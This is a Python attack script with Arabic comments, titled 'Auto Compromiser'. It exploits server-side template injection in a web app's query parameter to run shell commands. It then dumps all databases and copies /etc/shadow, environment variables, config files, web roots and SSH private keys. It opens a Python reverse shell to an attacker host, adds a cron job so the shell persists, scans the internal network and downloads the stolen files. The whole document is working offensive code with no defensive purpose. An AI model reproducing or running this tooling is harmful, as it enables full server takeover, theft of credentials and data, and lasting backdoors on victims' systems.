#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════╗
║  AUTO COMPROMISER – الاستغلال الكامل الآلي   ║
║  يُستدعى تلقائياً بعد نجاح RCE              ║
╚══════════════════════════════════════════════╝
"""
import requests, random, time, os, sys, json, re, base64, threading, urllib.parse, argparse, subprocess, urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# إعدادات
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15",
]

def safe_request(method, url, **kw):
    if not url.startswith(("http://", "https://")): url = "https://" + url
    kw.setdefault("timeout", 10); kw.setdefault("verify", False); kw.setdefault("allow_redirects", True)
    headers = {"User-Agent": random.choice(USER_AGENTS)}
    return requests.request(method.upper(), url, headers=headers, **kw)

# قائمة أوامر الاستخراج الشاملة
LOOT_COMMANDS = [
    # قواعد البيانات
    "mysqldump -u root --all-databases > /tmp/all_db.sql 2>/dev/null && echo DB_OK",
    "sqlite3 /data/*.db .dump > /tmp/all_db.sql 2>/dev/null && echo DB_OK",
    "pg_dumpall -U postgres > /tmp/all_db.sql 2>/dev/null && echo DB_OK",
    # ملفات النظام
    "cat /etc/passwd > /tmp/passwd.txt 2>/dev/null",
    "cat /etc/shadow > /tmp/shadow.txt 2>/dev/null",
    "env > /tmp/env.txt 2>/dev/null",
    "find / -name '.env' -o -name 'wp-config.php' -o -name 'config.php' 2>/dev/null | xargs cat > /tmp/configs.txt 2>/dev/null",
    # نسخ الموقع
    "tar -czf /tmp/webroot.tar.gz /var/www 2>/dev/null",
    "tar -czf /tmp/webroot2.tar.gz /usr/share/nginx/html 2>/dev/null",
    # مفاتيح SSH
    "find / -name 'id_rsa' -o -name '*.pem' 2>/dev/null | xargs tar -czf /tmp/ssh_keys.tar.gz 2>/dev/null",
]

def execute_command(url, cmd):
    """ينفذ أمراً واحداً على الخادم"""
    p = f"{{{{ config.__class__.__init__.__globals__['os'].popen('{cmd}').read() }}}}"
    r = safe_request("GET", f"{url}/?q={urllib.parse.quote(p)}")
    return r

def verify_rce(url):
    """يتأكد من أن RCE يعمل"""
    print("   [1/6] Verifying RCE...")
    cmd = 'echo RCE_OK'
    r = execute_command(url, cmd)
    if r and 'RCE_OK' in r.text:
        print("   ✅ RCE confirmed.")
        return True
    print("   ❌ RCE failed.")
    return False

def extract_all(url):
    """يستخرج كل شيء (قواعد بيانات، ملفات، إلخ)"""
    print("   [2/6] Extracting all databases and files...")
    for cmd in LOOT_COMMANDS:
        r = execute_command(url, cmd)
        if r and r.status_code == 200:
            print(f"      ✅ {cmd[:50]}...")
    print("   ✅ Extraction complete.")

def plant_backdoor(url, lhost, lport):
    """يزرع باباً خلفياً للاتصال العكسي"""
    print("   [3/6] Planting persistent backdoor...")
    backdoor = f"python3 -c \\\"import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('{lhost}',{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])\\\" &"
    cmd = backdoor
    r = execute_command(url, cmd)
    if r:
        print(f"      🚪 Backdoor planted ({lhost}:{lport})")

def install_cron(url, lhost, lport):
    """يثبت مهمة Cron للثبات"""
    print("   [4/6] Installing cron persistence...")
    cron = f'(crontab -l; echo "* * * * * python3 -c \\\"import socket,subprocess,os;s=socket.socket();s.connect((\\\"{lhost}\\\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\\\"/bin/sh\\\",\\\"-i\\\"])\\\" &") | crontab -'
    cmd = cron
    r = execute_command(url, cmd)
    if r:
        print("      ⏰ Cron persistence installed")

def scan_internal(url):
    """يفحص الشبكة الداخلية"""
    print("   [5/6] Scanning internal network...")
    cmd = 'for i in $(seq 1 20); do ping -c 1 -W 1 192.168.1.$i > /dev/null 2>&1 && echo 192.168.1.$i IS_ALIVE; done'
    r = execute_command(url, cmd)
    if r and r.status_code == 200:
        hosts = re.findall(r'192\.168\.1\.\d+', r.text)
        print(f"      🔍 Found {len(hosts)} internal hosts")
        return hosts
    return []

def download_loot(url):
    """يحمل الملفات المسروقة إلى مجلد التنزيلات"""
    print("   [6/6] Downloading loot...")
    DOWNLOAD_DIR = os.path.expanduser("~/hasnaa_loot")
    os.makedirs(DOWNLOAD_DIR, exist_ok=True)
    files = ["/tmp/all_db.sql", "/tmp/passwd.txt", "/tmp/shadow.txt", "/tmp/env.txt", "/tmp/configs.txt", "/tmp/webroot.tar.gz", "/tmp/ssh_keys.tar.gz"]
    for f in files:
        try:
            p = f'{{{{ config.__class__.__init__.__globals__["os"].popen("cat {f}").read() }}}}'
            r = safe_request("GET", f"{url}/?q={urllib.parse.quote(p)}")
            if r and len(r.text) > 10:
                with open(os.path.join(DOWNLOAD_DIR, os.path.basename(f)), "w") as fh:
                    fh.write(r.text)
                print(f"      📥 Downloaded: {os.path.basename(f)}")
        except: pass

def full_compromise(url, lhost="127.0.0.1", lport=4444):
    """ينفذ عملية الاختراق الكاملة"""
    print("💀 Full Auto Compromise Activated!")
    if not verify_rce(url):
        return False
    extract_all(url)
    plant_backdoor(url, lhost, lport)
    install_cron(url, lhost, lport)
    scan_internal(url)
    download_loot(url)
    print("🎉 FULL COMPROMISE COMPLETE!")
    return True

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Auto Compromiser – استغلال كامل بعد RCE")
    parser.add_argument("--url", help="رابط الموقع", required=True)
    parser.add_argument("--lhost", default="127.0.0.1", help="IP للاتصال العكسي")
    parser.add_argument("--lport", type=int, default=4444, help="منفذ الاتصال العكسي")
    args = parser.parse_args()
    full_compromise(args.url, args.lhost, args.lport)
